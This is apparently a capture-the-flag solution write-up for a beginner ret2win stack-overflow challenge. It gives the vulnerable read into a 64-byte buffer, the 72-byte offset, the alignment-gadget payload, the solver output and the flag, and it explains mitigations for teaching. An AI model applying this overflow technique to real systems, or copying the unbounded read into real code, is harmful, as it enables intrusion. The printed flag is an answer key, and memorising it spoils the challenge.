# Note Taker — solution

```
rectf26{r3t2w1n_15_th3_f1r57_5t3p}
```

## 1. Look at the binary before anything else

```bash
file dist/ret2win        # ELF 64-bit ... executable (not PIE)
nm dist/ret2win | grep ' T '
# 0000000000401276 T win
```

Two facts, both given away by the build:

* it is an `EXEC`, not a `PIE`, so the address of every function is fixed — no
  leak needed;
* `win` exists, is never called, and opens `/flag`.

This is the shape of a **ret2win**: overwrite the saved return address with the
address of a function that already does what you want.

## 2. The offset

```c
char buf[64];
read(0, buf, 200);        /* 136 more bytes than the buffer holds */
```

The frame is `buf[64]`, then the saved RBP (8 bytes), then the saved return
address, so the payload is 72 bytes of padding and then the address.

## 3. The alignment wrinkle

`win` calls `fopen()`. glibc's string functions use SSE instructions that fault
if the stack is not 16-byte aligned at the call, and `call` pushes 8 bytes — so
a bare overwrite usually lands 8 bytes off and crashes inside glibc rather than
in the challenge. One extra `ret` gadget before `win` pops 8 bytes and restores
the alignment:

```
'A' * 72 + p64(ret) + p64(win)
```

That is why the solver tries both orders and reports which one worked.

## 4. The exploit

```
[*] win @ 0x401276  (no PIE: the address is fixed)
[*] offset to saved RIP = 72 (64 buffer + 8 saved RBP)
[*] alignment ret gadget: yes
rectf26{r3t2w1n_15_th3_f1r57_5t3p}
```

## 5. What the protections would have done

| protection | effect on this exploit |
|------------|------------------------|
| stack canary | none of this works: the overwrite is caught at return |
| PIE | would need an address leak first |
| NX | does not apply — we jump to existing code, not to our own shellcode |
| RELRO | irrelevant here; it matters for GOT overwrites |

`checksec dist/ret2win` shows no canary and no PIE, deliberately: the first pwn
challenge should teach the shape of a stack overflow, not three mitigations at
once.

## 6. Reproducing

```bash
docker compose up -d --build      # or: ./solution/run.sh
python3 solution/solve.py --port 8101
```

## References

* Aleph One, *Smashing the Stack for Fun and Profit*, Phrack 49 (1996) — the
  article this challenge descends from: <http://phrack.org/issues/49/14.html>
* pwnable.tw — the classic beginner ret2* tasks: <https://pwnable.tw/>
* TryHackMe, *PWN101*, a widely used first-overflow room:
  <https://tryhackme.com/room/pwn101>
* pwntools documentation (ELF, ROP, remote):
  <https://docs.pwntools.com/en/stable/>
* OWASP, *Buffer Overflow*:
  <https://owasp.org/www-community/vulnerabilities/Buffer_Overflow>
